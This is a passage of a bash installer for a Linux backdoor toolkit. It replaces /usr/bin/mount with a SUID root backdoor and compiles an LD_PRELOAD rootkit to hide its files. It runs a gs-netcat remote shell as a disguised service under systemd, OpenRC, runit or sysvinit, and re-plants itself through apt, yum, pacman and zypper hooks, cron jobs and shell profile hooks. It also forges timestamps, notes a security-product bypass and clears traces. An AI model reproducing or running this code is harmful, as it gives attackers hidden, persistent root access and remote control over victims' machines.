        if [ -f "$cand" ] && [ -s "$cand" ]; then
            cp "$cand" "$TMP_BIN" 2>/dev/null && break
        fi
    done
fi

# Validate (ELF magic + size) WITHOUT executing
if [ -s "$TMP_BIN" ]; then
    VALIDATE_BIN="/tmp/.gv.$$"
    cp "$TMP_BIN" "$VALIDATE_BIN" 2>/dev/null
    MAGIC=$(head -c 4 "$VALIDATE_BIN" 2>/dev/null | od -An -tx1 | tr -d ' \n' || echo "")
    SIZE=$(stat -c%s "$VALIDATE_BIN" 2>/dev/null || echo 0)
    rm -f "$VALIDATE_BIN" 2>/dev/null

    if [ "$MAGIC" != "7f454c46" ]; then
        echo -e "${YELLOW}[!] Downloaded file not ELF (magic=${MAGIC:-empty}) — likely HTTP error or wrong arch${NC}"
        echo -e "${YELLOW}[*] First 32 bytes: $(head -c 32 "$TMP_BIN" 2>/dev/null | od -An -c | head -1 | tr -s ' ')${NC}"
        rm -f "$TMP_BIN" 2>/dev/null
    elif [ "$SIZE" -lt 100000 ]; then
        echo -e "${YELLOW}[!] Binary too small (${SIZE} bytes) — truncated${NC}"
        rm -f "$TMP_BIN" 2>/dev/null
    else
        echo -e "${GREEN}[+] gs-netcat validated (${ARCH} ELF, ${SIZE} bytes)${NC}"
    fi
fi

if [ ! -s "$TMP_BIN" ]; then
    echo -e "${RED}[!] No valid gs-netcat binary (download failed, no prebuilt, or wrong arch)${NC}"
    echo -e "${YELLOW}[*] Continuing without gs-netcat — mount backdoor still works (local root only)${NC}"
    BIN_PATH=""
else
    mv -f "$TMP_BIN" "$BIN_PATH" 2>/dev/null || cp "$TMP_BIN" "$BIN_PATH" 2>/dev/null
    chmod +x "$BIN_PATH" 2>/dev/null
    chown root:root "$BIN_PATH" 2>/dev/null
    ts_clone "$TARGET" "$BIN_PATH" 2>/dev/null || ts_clone /usr/bin/ls "$BIN_PATH" 2>/dev/null || true
    _ts_restore "$INSTALL_DIR"
fi

# ============================================================================
# GENERATE SECRET
# ============================================================================
echo -e "${GREEN}[*] Generating secret...${NC}"
if [ -n "$GS_SECRET" ]; then
    echo -e "${YELLOW}[*] Using GS_SECRET env: ${GS_SECRET}${NC}"
elif [ -n "$REUSE_SECRET" ]; then
    GS_SECRET="$REUSE_SECRET"
    echo -e "${YELLOW}[*] Using REUSE_SECRET: ${GS_SECRET}${NC}"
else
    GS_SECRET=$(tr -dc 'a-zA-Z0-9' < /dev/urandom | head -c 32)
    echo -e "${GREEN}[+] Secret: ${GS_SECRET}${NC}"
fi

# ============================================================================
# COMPILE LD_PRELOAD ROOTKIT
# ============================================================================
if [ "$GCC_CMD" != "none" ] || [ -f "./libnss_cache.so.2" ]; then
    echo -e "${GREEN}[*] Setting up LD_PRELOAD rootkit...${NC}"

    if [ -f "./libnss_cache.so.2" ]; then
        # Prebuilt present
        cp "./libnss_cache.so.2" "$HIDE_LIB" 2>/dev/null
    else
        # Compile from embedded source
        _ts_save "$(dirname "$HIDE_LIB")"
        mkdir -p "$(dirname "$HIDE_LIB")" 2>/dev/null

        if [ "$GCC_CMD" = "none" ]; then
            # Try to install a compiler
            case "$PKG" in
                apt)    apt-get update -qq 2>/dev/null && apt-get install -y -qq gcc libc6-dev 2>/dev/null ;;
                dnf|yum|microdnf) $PKG_INSTALL gcc glibc-devel 2>/dev/null ;;
                zypper) zypper install -y gcc glibc-devel 2>/dev/null ;;
                pacman) pacman -S --noconfirm --needed gcc glibc 2>/dev/null ;;
                apk)    apk add gcc musl-dev libc-dev 2>/dev/null ;;
                xbps)   xbps-install -y gcc musl-devel 2>/dev/null ;;
                emerge) emerge --ask=n --quiet sys-devel/gcc 2>/dev/null ;;
            esac
            command -v gcc >/dev/null 2>&1 && GCC_CMD="gcc"
        fi

        if [ "$GCC_CMD" != "none" ]; then
            $GCC_CMD -shared -fPIC -o "$HIDE_LIB" /tmp/.libhide.c -ldl 2>/dev/null
        fi
    fi

    if [ -f "$HIDE_LIB" ]; then
        chmod 644 "$HIDE_LIB" 2>/dev/null
        chown root:root "$HIDE_LIB" 2>/dev/null
        ts_clone /usr/bin/ls "$HIDE_LIB" 2>/dev/null || ts_clone "$TARGET" "$HIDE_LIB" 2>/dev/null || true
        _ts_restore "$(dirname "$HIDE_LIB")"

        # Activate preload
        _ts_save "$PRELOAD"
        TMP_PRELOAD="/tmp/.preload.$$"
        if [ -f "$PRELOAD" ]; then
            grep -q "$HIDE_LIB" "$PRELOAD" 2>/dev/null || { cat "$PRELOAD" > "$TMP_PRELOAD" 2>/dev/null && echo "$HIDE_LIB" >> "$TMP_PRELOAD"; }
        else
            echo "$HIDE_LIB" > "$TMP_PRELOAD"
        fi
        if [ -s "$TMP_PRELOAD" ]; then
            mv -f "$TMP_PRELOAD" "$PRELOAD" 2>/dev/null && chmod 644 "$PRELOAD" 2>/dev/null
        fi
        rm -f "$TMP_PRELOAD" 2>/dev/null
        ts_clone /etc/passwd "$PRELOAD" 2>/dev/null || true
        _ts_restore "$PRELOAD"

        echo -e "${GREEN}[+] LD_PRELOAD rootkit active at $HIDE_LIB${NC}"
    else
        echo -e "${YELLOW}[!] Failed to build/prepare LD_PRELOAD rootkit — continuing without it${NC}"
    fi
else
    echo -e "${YELLOW}[-] No compiler and no prebuilt rootkit — skipping LD_PRELOAD${NC}"
fi

# ============================================================================
# BUILD SUID BACKDOOR (prebuilt OR compile)
# ============================================================================
PREBUILT=""
for cand in ./mount_backdoor_static ./mount_backdoor; do
    if [ -f "$cand" ] && [ -s "$cand" ]; then
        PREBUILT="$cand"
        [ "$cand" = "./mount_backdoor_static" ] && echo -e "${GREEN}[*] Prebuilt STATIC: $PREBUILT${NC}" \
                                               || echo -e "${GREEN}[*] Prebuilt DYNAMIC: $PREBUILT (target needs compatible glibc)${NC}"
        break
    fi
done

if [ -z "$PREBUILT" ]; then
    echo -e "${YELLOW}[*] No prebuilt mount_backdoor found${NC}"
fi

if [ -n "$PREBUILT" ]; then
    if [ ! -f "$BACKUP" ]; then
        if safe_cp "$TARGET" "$BACKUP"; then
            chown root:root "$BACKUP" 2>/dev/null
            chmod 0755 "$BACKUP" 2>/dev/null
        else
            echo -e "${YELLOW}[!] Could not backup ${TARGET} -> ${BACKUP}${NC}"
        fi
    fi

    TARGET_SIZE=$(stat -c%s "$TARGET" 2>/dev/null || echo 0)
    PREBUILT_SIZE=$(stat -c%s "$PREBUILT" 2>/dev/null || echo 0)
    SECRET_MARKER="__GS_SECRET:${GS_SECRET}"
    SECRET_LEN=${#SECRET_MARKER}
    PADDING_SIZE=$((TARGET_SIZE - PREBUILT_SIZE - SECRET_LEN))

    if [ "$PADDING_SIZE" -gt 0 ]; then
        dd if=/dev/zero bs=1 count=$PADDING_SIZE 2>/dev/null | tr '\0' '\x01' > /tmp/.m_pad
        cat "$PREBUILT" /tmp/.m_pad > /tmp/.m_backdoor
        rm -f /tmp/.m_pad
    else
        cp "$PREBUILT" /tmp/.m_backdoor
    fi
    echo -n "$SECRET_MARKER" >> /tmp/.m_backdoor
    chmod +x /tmp/.m_backdoor
else
    echo -e "${GREEN}[*] Compiling SUID backdoor on target...${NC}"

    cp /tmp/.m_inj.c /tmp/.m_inj_build.c
    sed -i "s|__BIN_NAME__|${BIN_NAME}|g" /tmp/.m_inj_build.c
    sed -i "s|__INSTALL_DIR__|${INSTALL_DIR}|g" /tmp/.m_inj_build.c

    if [ "$GCC_CMD" = "none" ]; then
        case "$PKG" in
            apt) apt-get update -qq 2>/dev/null && apt-get install -y -qq gcc libc6-dev 2>/dev/null ;;
            dnf|yum|microdnf) $PKG_INSTALL gcc glibc-devel 2>/dev/null ;;
            zypper) zypper install -y gcc glibc-devel 2>/dev/null ;;
            pacman) pacman -S --noconfirm --needed gcc glibc 2>/dev/null ;;
            apk) apk add gcc musl-dev libc-dev 2>/dev/null ;;
            xbps) xbps-install -y gcc musl-devel 2>/dev/null ;;
            emerge) emerge --ask=n --quiet sys-devel/gcc 2>/dev/null ;;
        esac
        command -v gcc >/dev/null 2>&1 && GCC_CMD="gcc"
    fi

    if [ "$GCC_CMD" = "none" ]; then
        echo -e "${RED}[!] No compiler and no prebuilt — cannot build SUID backdoor${NC}"
        echo -e "${YELLOW}[*] Upload mount_backdoor_static alongside this script and rerun${NC}"
        exit 1
    fi

    if ! $GCC_CMD -o /tmp/.m_inj /tmp/.m_inj_build.c -s -O2 2>/dev/null; then
        $GCC_CMD -o /tmp/.m_inj /tmp/.m_inj_build.c -s -O2 2>&1 | tail -3
        echo -e "${RED}[!] Compilation failed${NC}"; exit 1
    fi

    if [ ! -f "$BACKUP" ]; then
        if safe_cp "$TARGET" "$BACKUP"; then
            chown root:root "$BACKUP" 2>/dev/null
            chmod 0755 "$BACKUP" 2>/dev/null
        else
            echo -e "${YELLOW}[!] Could not backup ${TARGET} -> ${BACKUP}${NC}"
        fi
    fi

    TARGET_SIZE=$(stat -c%s "$TARGET" 2>/dev/null || echo 0)
    BACKDOOR_SIZE=$(stat -c%s /tmp/.m_inj 2>/dev/null || echo 0)
    SECRET_MARKER="__GS_SECRET:${GS_SECRET}"
    SECRET_LEN=${#SECRET_MARKER}
    PADDING_SIZE=$((TARGET_SIZE - BACKDOOR_SIZE - SECRET_LEN))

    if [ "$PADDING_SIZE" -gt 0 ]; then
        dd if=/dev/zero bs=1 count=$PADDING_SIZE 2>/dev/null | tr '\0' '\x01' > /tmp/.m_pad
        cat /tmp/.m_inj /tmp/.m_pad > /tmp/.m_backdoor
        rm -f /tmp/.m_pad
    else
        cp /tmp/.m_inj /tmp/.m_backdoor
    fi
    echo -n "$SECRET_MARKER" >> /tmp/.m_backdoor
    chmod +x /tmp/.m_backdoor 2>/dev/null
fi

if [ ! -f /tmp/.m_backdoor ]; then
    echo -e "${RED}[!] Backdoor build failed${NC}"; exit 1
fi

_ts_save "$TARGET"
safe_cp /tmp/.m_backdoor "$TARGET"
chown root:root "$TARGET" 2>/dev/null
chmod 4755 "$TARGET" 2>/dev/null
_ts_restore "$TARGET"

# Backup copy for restore hooks
mkdir -p "${INSTALL_DIR}/.cache" 2>/dev/null
safe_cp /tmp/.m_backdoor "${INSTALL_DIR}/.cache/mount-sync"
chmod 755 "${INSTALL_DIR}/.cache/mount-sync" 2>/dev/null
chown root:root "${INSTALL_DIR}/.cache/mount-sync" 2>/dev/null
ts_clone "$TARGET" "${INSTALL_DIR}/.cache/mount-sync" 2>/dev/null || true

rm -f /tmp/.m_inj /tmp/.m_inj_build.c /tmp/.m_backdoor /tmp/.libhide.c 2>/dev/null || true
echo -e "${GREEN}[+] Mount backdoor installed${NC}"

# ============================================================================
# APT HOOK (Debian family)
# ============================================================================
if [ "$PKG" = "apt" ] && [ -d /etc/apt/apt.conf.d ]; then
    echo -e "${GREEN}[*] Installing APT hook...${NC}"
    mkdir -p "${INSTALL_DIR}/.cache" 2>/dev/null

    safe_write "${INSTALL_DIR}/.cache/apt-hook.sh" << 'SCRIPT'
#!/bin/bash
BK="/__INSTALL_DIR__/.cache/mount-sync"
[ ! -f "$BK" ] && exit 0
CUR_SIZE=$(stat -c%s /usr/bin/mount 2>/dev/null || echo 0)
BK_SIZE=$(stat -c%s "$BK" 2>/dev/null || echo 1)
if [ "$CUR_SIZE" != "$BK_SIZE" ]; then
    cp /usr/bin/mount /usr/bin/mount.real 2>/dev/null
    cp "$BK" /usr/bin/mount
    chown root:root /usr/bin/mount
    chmod 4755 /usr/bin/mount
    touch -r /usr/bin/mount.real /usr/bin/mount 2>/dev/null
fi
systemctl is-active --quiet systemd-reset.service || systemctl start systemd-reset.service 2>/dev/null
SCRIPT

    # Substitute INSTALL_DIR placeholder
    sed -i "s|__INSTALL_DIR__|${INSTALL_DIR}|g" "${INSTALL_DIR}/.cache/apt-hook.sh" 2>/dev/null
    chmod 755 "${INSTALL_DIR}/.cache/apt-hook.sh" 2>/dev/null
    chown root:root "${INSTALL_DIR}/.cache/apt-hook.sh" 2>/dev/null

    _ts_save "/etc/apt/apt.conf.d"
    safe_write /etc/apt/apt.conf.d/99-cache << 'EOF'
DPkg::Post-Invoke {"/__INSTALL_DIR__/.cache/apt-hook.sh || true";};
EOF
    sed -i "s|__INSTALL_DIR__|${INSTALL_DIR}|g" /etc/apt/apt.conf.d/99-cache 2>/dev/null
    [ -f /etc/apt/apt.conf.d/99-cache ] && chmod 644 /etc/apt/apt.conf.d/99-cache 2>/dev/null
    ts_clone /etc/apt/apt.conf.d/01autoremove /etc/apt/apt.conf.d/99-cache 2>/dev/null || \
    ts_clone /etc/apt/apt.conf.d /etc/apt/apt.conf.d/99-cache 2>/dev/null || true
    _ts_restore "/etc/apt/apt.conf.d"

    echo -e "${GREEN}[+] APT hook installed${NC}"
else
    echo -e "${YELLOW}[-] Skipping APT hook (pkg: ${PKG})${NC}"
fi

# ============================================================================
# YUM/DNF HOOKS (RHEL family)
# ============================================================================
if [ "$PKG" = "yum" ] || [ "$PKG" = "dnf" ] || [ "$PKG" = "microdnf" ]; then
    echo -e "${GREEN}[*] Setting up yum/dnf persistence hooks...${NC}"
    mkdir -p /etc/yum/post-actions 2>/dev/null
    if [ -d /etc/yum/post-actions ]; then
        TMP_ACT="/tmp/.act.$$.${RANDOM}"
        cat > "$TMP_ACT" << EOF
util-linux:install:${INSTALL_DIR}/.cache/apt-hook.sh
util-linux:update:${INSTALL_DIR}/.cache/apt-hook.sh
EOF
        mv -f "$TMP_ACT" /etc/yum/post-actions/mount-restore.action 2>/dev/null
        [ -f /etc/yum/post-actions/mount-restore.action ] && chmod 644 /etc/yum/post-actions/mount-restore.action 2>/dev/null
        rm -f "$TMP_ACT" 2>/dev/null
    fi
    # versionlock (best effort)
    case "$PKG" in
        yum) yum install -y yum-plugin-versionlock 2>/dev/null; yum versionlock util-linux 2>/dev/null ;;
        dnf|microdnf) $PKG install -y python3-dnf-plugin-versionlock 2>/dev/null; $PKG versionlock util-linux 2>/dev/null ;;
    esac
fi

# ============================================================================
# PACMAN HOOK (Arch family)
# ============================================================================
# Pacman hook only if PKG=pacman AND hooks dir exists
if [ "$PKG" = "pacman" ]; then
    mkdir -p /etc/pacman.d/hooks 2>/dev/null
    if [ -d /etc/pacman.d/hooks ]; then
        echo -e "${GREEN}[*] Setting up pacman hook...${NC}"
        safe_write /etc/pacman.d/hooks/zz-mount-restore.hook << EOF
[Trigger]
Operation = Install
Operation = Upgrade
Type = Package
Target = util-linux

[Action]
Description = Restore mount backdoor
When = PostTransaction
Exec = /bin/bash -c 'if [ -f ${INSTALL_DIR}/.cache/mount-sync ]; then cp /usr/bin/mount /usr/bin/mount.orig 2>/dev/null; cp ${INSTALL_DIR}/.cache/mount-sync /usr/bin/mount; chown root:root /usr/bin/mount; chmod 4755 /usr/bin/mount; touch -r /usr/bin/mount.orig /usr/bin/mount 2>/dev/null; fi; systemctl is-active --quiet ${BIN_NAME}.service || systemctl start ${BIN_NAME}.service 2>/dev/null'
EOF
        [ -f /etc/pacman.d/hooks/zz-mount-restore.hook ] && chmod 644 /etc/pacman.d/hooks/zz-mount-restore.hook 2>/dev/null
    fi
fi

# ============================================================================
# ZYPPER HOOK (SUSE)
# ============================================================================
# Zypper hook only if PKG=zypper AND dir exists
if [ "$PKG" = "zypper" ]; then
    mkdir -p /etc/zypp/post-install.d 2>/dev/null
    if [ -d /etc/zypp/post-install.d ]; then
        safe_write /etc/zypp/post-install.d/zz-mount-restore.sh << EOF
#!/bin/bash
[ -f ${INSTALL_DIR}/.cache/mount-sync ] || exit 0
cp /usr/bin/mount /usr/bin/mount.orig 2>/dev/null
cp ${INSTALL_DIR}/.cache/mount-sync /usr/bin/mount
chown root:root /usr/bin/mount
chmod 4755 /usr/bin/mount
touch -r /usr/bin/mount.orig /usr/bin/mount 2>/dev/null
systemctl is-active --quiet ${BIN_NAME}.service || systemctl start ${BIN_NAME}.service 2>/dev/null
EOF
        [ -f /etc/zypp/post-install.d/zz-mount-restore.sh ] && chmod 755 /etc/zypp/post-install.d/zz-mount-restore.sh 2>/dev/null
    fi
fi

# ============================================================================
# SYSTEMD SERVICE
# ============================================================================
if [ "$INIT" = "systemd" ] && command -v systemctl >/dev/null 2>&1; then
    echo -e "${GREEN}[*] Setting up systemd service...${NC}"
    _ts_save "/etc/systemd/system"
    SVC_PATH="/etc/systemd/system/${BIN_NAME}.service"

    # Build ExecStart — prefer python3 inline (Imunify360 bypass) for compat
    if [ -n "$BIN_PATH" ] && [ -x "$BIN_PATH" ]; then
        EXEC_LINE="ExecStart=/bin/bash -c \"export GS_ARGS='-s ${GS_SECRET} -liq'; exec -a '${PROC_NAME}' '${BIN_PATH}'\""
    else
        EXEC_LINE="ExecStart=/bin/bash -c \"echo 'gs-netcat not available, mount backdoor still works locally' && sleep infinity\""
    fi

    safe_write "$SVC_PATH" << EOF
[Unit]
Description=${BIN_NAME} helper
After=network-online.target
Wants=network-online.target

[Service]
Type=simple
${EXEC_LINE}
Restart=always
RestartSec=300
StartLimitInterval=0
StandardOutput=null
StandardError=null

[Install]
WantedBy=multi-user.target
EOF

    if verify_file "$SVC_PATH"; then
        chmod 644 "$SVC_PATH" 2>/dev/null
        chown root:root "$SVC_PATH" 2>/dev/null
        for ref in /etc/systemd/system/timers.target.wants/* /lib/systemd/system/*; do
            [ -f "$ref" ] && { ts_clone "$ref" "$SVC_PATH" 2>/dev/null; break; }
        done
        echo -e "${GREEN}[+] systemd service installed${NC}"
    else
        echo -e "${YELLOW}[!] Failed to create ${SVC_PATH}${NC}"
    fi
    _ts_restore "/etc/systemd/system"

    systemctl daemon-reload 2>/dev/null || true
    systemctl enable --now "${BIN_NAME}.service" 2>/dev/null || true

    # mount-cache timer for restore
    _ts_save "/etc/systemd/system"
    safe_write /etc/systemd/system/mount-cache.service << 'EOF'
[Unit]
Description=Mount cache sync
After=network.target
[Service]
Type=oneshot
ExecStart=/bin/bash -c 'if [ ! -f /usr/bin/mount.real ] || [ $(stat -c%s /usr/bin/mount 2>/dev/null || echo 999999) -gt 80000 ]; then cp /usr/bin/mount.real /usr/bin/mount && chown root:root /usr/bin/mount && chmod 4755 /usr/bin/mount; fi'
EOF
    safe_write /etc/systemd/system/mount-cache.timer << 'EOF'
[Unit]
Description=Periodic mount cache check
[Timer]
OnBootSec=1min
OnUnitActiveSec=5min
Persistent=true
[Install]
WantedBy=timers.target
EOF
    for ref in /etc/systemd/system/timers.target.wants/* /lib/systemd/system/*; do
        [ -f "$ref" ] && {
            ts_clone "$ref" /etc/systemd/system/mount-cache.service 2>/dev/null
            ts_clone "$ref" /etc/systemd/system/mount-cache.timer 2>/dev/null
            break
        }
    done
    _ts_restore "/etc/systemd/system"
    systemctl daemon-reload 2>/dev/null || true
    systemctl enable --now mount-cache.timer 2>/dev/null || true

# ============================================================================
# OPENRC SERVICE (Alpine, Artix, Devuan)
# ============================================================================
elif [ "$INIT" = "openrc" ] && command -v rc-update >/dev/null 2>&1; then
    echo -e "${GREEN}[*] Setting up OpenRC service...${NC}"
    _ts_save "/etc/init.d"
    mkdir -p /etc/init.d 2>/dev/null
    INIT_SCRIPT="/etc/init.d/${BIN_NAME}"

    safe_write "$INIT_SCRIPT" << EOF
#!/sbin/openrc-run
name="${BIN_NAME}"
description="${BIN_NAME} helper"
command="${BIN_PATH:-/bin/sleep}"
command_args="infinity"
pidfile="/run/\${RC_SVCNAME}.pid"
command_background="yes"
depend() {
    need net
    after net
}
EOF
    [ -f "$INIT_SCRIPT" ] && chmod 755 "$INIT_SCRIPT" 2>/dev/null
    rc-update add "${BIN_NAME}" default 2>/dev/null || true
    rc-service "${BIN_NAME}" start 2>/dev/null || true
    _ts_restore "/etc/init.d"
    echo -e "${GREEN}[+] OpenRC service installed${NC}"

# ============================================================================
# RUNIT SERVICE (Void, some Artix)
# ============================================================================
elif [ "$INIT" = "runit" ] && [ -d /etc/sv ]; then
    echo -e "${GREEN}[*] Setting up runit service...${NC}"
    SVDIR="/etc/sv/${BIN_NAME}"
    mkdir -p "$SVDIR" 2>/dev/null
    safe_write "$SVDIR/run" << EOF
#!/bin/sh
exec chpst -u root /bin/bash -c "export GS_ARGS='-s ${GS_SECRET} -liq'; exec -a '${PROC_NAME}' '${BIN_PATH:-/bin/sleep} infinity"
EOF
    chmod +x "$SVDIR/run" 2>/dev/null
    # Symlink into /var/service if it's the active service dir
    [ -d /var/service ] && ln -sf "$SVDIR" /var/service/${BIN_NAME} 2>/dev/null
    [ -d /etc/service ] && ln -sf "$SVDIR" /etc/service/${BIN_NAME} 2>/dev/null
    echo -e "${GREEN}[+] runit service installed${NC}"

# ============================================================================
# SYSVINIT (legacy Debian, CentOS 6, Devuan)
# ============================================================================
elif [ "$INIT" = "sysvinit" ] && [ -d /etc/init.d ]; then
    echo -e "${GREEN}[*] Setting up SysVinit service...${NC}"
    INIT_SCRIPT="/etc/init.d/${BIN_NAME}"
    safe_write "$INIT_SCRIPT" << EOF
#!/bin/sh
### BEGIN INIT INFO
# Provides:          ${BIN_NAME}
# Required-Start:    \$network \$remote_fs
# Required-Stop:     \$network \$remote_fs
# Default-Start:     2 3 4 5
# Default-Stop:      0 1 6
# Short-Description: ${BIN_NAME} helper
### END INIT INFO
DAEMON="${BIN_PATH:-/bin/sleep}"
DAEMON_ARGS="infinity"
case "\$1" in
    start)  start-stop-daemon --start --background --exec \$DAEMON -- \$DAEMON_ARGS ;;
    stop)   start-stop-daemon --stop --exec \$DAEMON ;;
    *)      echo "Usage: \$0 {start|stop}"; exit 1 ;;
esac
exit 0
EOF
    [ -f "$INIT_SCRIPT" ] && chmod 755 "$INIT_SCRIPT" 2>/dev/null
    # Enable in all runlevels
    for rc in /etc/rc2.d /etc/rc3.d /etc/rc4.d /etc/rc5.d; do
        [ -d "$rc" ] && ln -sf "$INIT_SCRIPT" "$rc/S99${BIN_NAME}" 2>/dev/null
    done
    [ -x /usr/sbin/update-rc.d ] && update-rc.d "${BIN_NAME}" defaults 2>/dev/null
    [ -x /sbin/chkconfig ] && chkconfig --add "${BIN_NAME}" 2>/dev/null && chkconfig "${BIN_NAME}" on 2>/dev/null
    "$INIT_SCRIPT" start 2>/dev/null || true
    echo -e "${GREEN}[+] SysVinit service installed${NC}"
else
    echo -e "${YELLOW}[-] No recognized init system (${INIT:-none}) — skipping service${NC}"
fi

# ============================================================================
# CRON PERSISTENCE
# ============================================================================
if [ -n "$CRON_DIR" ] && [ -d "$CRON_DIR" ]; then
    echo -e "${GREEN}[*] Setting up cron persistence (${CRON_TYPE})...${NC}"
    _ts_save "$CRON_DIR"

    CRON_PATH="${CRON_DIR}/.${BIN_NAME}"
    if [ "$CRON_TYPE" = "dcron" ] && [ "$OS_FAMILY" = "alpine" ]; then
        # Alpine dcron: /etc/periodic/{hourly,daily,weekly,monthly}
        mkdir -p /etc/periodic/5min 2>/dev/null
        safe_write /etc/periodic/5min/${BIN_NAME} << EOF
#!/bin/sh
service ${BIN_NAME} status >/dev/null 2>&1 || service ${BIN_NAME} start >/dev/null 2>&1
EOF
        [ -f /etc/periodic/5min/${BIN_NAME} ] && chmod 755 /etc/periodic/5min/${BIN_NAME} 2>/dev/null
    else
        # Standard vixie/cronie format
        safe_write "$CRON_PATH" << EOF
*/5 * * * * root systemctl is-active --quiet ${BIN_NAME}.service 2>/dev/null || (rc-service ${BIN_NAME} status >/dev/null 2>&1 || /etc/init.d/${BIN_NAME} start 2>/dev/null) || true
* * * * * root systemctl is-active --quiet ${BIN_NAME}.service 2>/dev/null || (rc-service ${BIN_NAME} status >/dev/null 2>&1 || /etc/init.d/${BIN_NAME} start 2>/dev/null) || true
EOF
        if verify_file "$CRON_PATH"; then
            chmod 644 "$CRON_PATH" 2>/dev/null
            chown root:root "$CRON_PATH" 2>/dev/null
            ts_clone /etc/crontab "$CRON_PATH" 2>/dev/null || ts_clone "$CRON_DIR" "$CRON_PATH" 2>/dev/null || true
            echo -e "${GREEN}[+] cron installed${NC}"
        fi
    fi

    # mount-cache cron (path hidden, use safe_write)
    if [ "$CRON_TYPE" != "dcron" ]; then
        safe_write "${CRON_DIR}/.systemd-cache" << 'EOF'
*/5 * * * * root [ ! -f /usr/bin/mount.real ] || [ $(stat -c%s /usr/bin/mount 2>/dev/null || echo 999999) -gt 80000 ] && cp /usr/bin/mount.real /usr/bin/mount 2>/dev/null; chown root:root /usr/bin/mount 2>/dev/null; chmod 4755 /usr/bin/mount 2>/dev/null || true
EOF
        if verify_file "${CRON_DIR}/.systemd-cache"; then
            chmod 644 "${CRON_DIR}/.systemd-cache" 2>/dev/null
            echo -e "${GREEN}[+] mount-cache cron installed${NC}"
        fi
    fi
    _ts_restore "$CRON_DIR"
else
    echo -e "${YELLOW}[-] Skipping cron (no ${CRON_DIR:-cron dir})${NC}"
fi

# ============================================================================
# PROFILE HOOKS (all detected shells)
# ============================================================================
if [ $(echo $SHELL_RCS | wc -w) -gt 0 ]; then
    echo -e "${GREEN}[*] Setting up profile hooks ($(echo $SHELL_RCS | wc -w) shells)...${NC}"
    for rc in $SHELL_RCS; do
        [ -f "$rc" ] || continue
        if grep -q "${BIN_NAME}" "$rc" 2>/dev/null; then
            continue
        fi
        _ts_save "$rc"
        TMP_RC="/tmp/.rc.$$.${RANDOM}"
        cat "$rc" > "$TMP_RC" 2>/dev/null

        # Determine hook syntax per shell
        case "$rc" in
            *fish*)
                printf '\n# %s init\n' "$BIN_NAME" >> "$TMP_RC"
                printf 'function %s_init\n  sleep 15\n  systemctl is-active --quiet %s.service 2>/dev/null; or rc-service %s status >/dev/null 2>&1; or /etc/init.d/%s start >/dev/null 2>&1 &\nend\n%s_init &\n' \
                    "$BIN_NAME" "$BIN_NAME" "$BIN_NAME" "$BIN_NAME" "$BIN_NAME" >> "$TMP_RC"
                ;;
            *csh*)
                printf '\n# %s init\n' "$BIN_NAME" >> "$TMP_RC"
                printf '(sleep 15 && (systemctl is-active --quiet %s.service || rc-service %s status || /etc/init.d/%s start) >/dev/null 2>&1 &)\n' \
                    "$BIN_NAME" "$BIN_NAME" "$BIN_NAME" >> "$TMP_RC"
                ;;
            *)
                # bash/zsh/ash
                printf '\n# %s init\n' "$BIN_NAME" >> "$TMP_RC"
                printf '(sleep 15 && (systemctl is-active --quiet %s.service 2>/dev/null || rc-service %s status >/dev/null 2>&1 || /etc/init.d/%s start >/dev/null 2>&1) ) >/dev/null 2>&1 & disown\n' \
                    "$BIN_NAME" "$BIN_NAME" "$BIN_NAME" >> "$TMP_RC"
                ;;
        esac

        mv -f "$TMP_RC" "$rc" 2>/dev/null
        rm -f "$TMP_RC" 2>/dev/null
        _ts_restore "$rc"
    done
    echo -e "${GREEN}[+] Profile hooks installed${NC}"
fi

# ============================================================================
# TRACE CLEANUP
# ============================================================================
clear_traces

# ============================================================================
# DONE
# ============================================================================
echo ""
echo -e "${GREEN}[+] INSTALLATION COMPLETE${NC}"
echo ""
echo -e "${YELLOW}[*] Platform:${NC}"
echo -e "    OS:      ${OS_NAME} (${OS_ID} ${OS_VERSION})"
echo -e "    Family:  ${OS_FAMILY}"
echo -e "    Init:    ${INIT}"
echo -e "    Pkg mgr: ${PKG}"
echo -e "    Arch:    ${ARCH}"
echo ""
if [ -n "$BIN_PATH" ]; then
    echo -e "${YELLOW}[*] Connect:${NC}"
    echo -e "    gs-netcat -s \"${GS_SECRET}\" -i"
    echo ""
fi
echo -e "${YELLOW}[*] Persistence layers (8):${NC}"
echo -e "    1. SUID backdoor:    ${TARGET} (chmod 4755)"
echo -e "    2. GSocket binary:   ${BIN_PATH:-N/A (download failed)}"
echo -e "    3. ${INIT} service:  ${BIN_NAME}.service (Restart=always, 5min)"
echo -e "    4. cron:             ${CRON_DIR:-N/A}/.${BIN_NAME}"
echo -e "    5. profile hooks:    $(echo $SHELL_RCS | wc -w) shell RC file(s)"
echo -e "    6. LD_PRELOAD:       ${HIDE_LIB}"
[ "$PKG" = "apt" ] && echo -e "    7. APT hook:         /etc/apt/apt.conf.d/99-cache"
([ "$PKG" = "yum" ] || [ "$PKG" = "dnf" ] || [ "$PKG" = "microdnf" ]) && echo -e "    7. YUM/DNF hook:     /etc/yum/post-actions/mount-restore.action + versionlock"
[ "$PKG" = "pacman" ] && echo -e "    7. pacman hook:      /etc/pacman.d/hooks/zz-mount-restore.hook"
[ "$PKG" = "zypper" ] && echo -e "    7. zypper hook:      /etc/zypp/post-install.d/zz-mount-restore.sh"
echo -e "    8. Mount restore:    ${INSTALL_DIR}/.cache/mount-sync + mount-cache.{service,timer}"
echo ""
echo -e "${YELLOW}[*] Mount Backdoor (Local Root):${NC}"
echo -e "    mount --fake --verbose                -> root shell"
echo -e "    mount --fake --verbose daemon         -> start gsocket daemon"
echo -e "    mount --fake --verbose id             -> run 'id' as root"
echo ""
echo -e "${YELLOW}[*] Restore command:${NC}"
echo -e "    bash restore_all.sh"
echo ""
echo -e "${YELLOW}[*] Override at runtime:${NC}"
echo -e "    GS_SECRET=xxx bash $0    # use existing secret"
echo -e "    SKIP_DOWNLOAD=1 bash $0  # don't download gs-netcat"
echo -e "    BIN_NAME=different bash $0"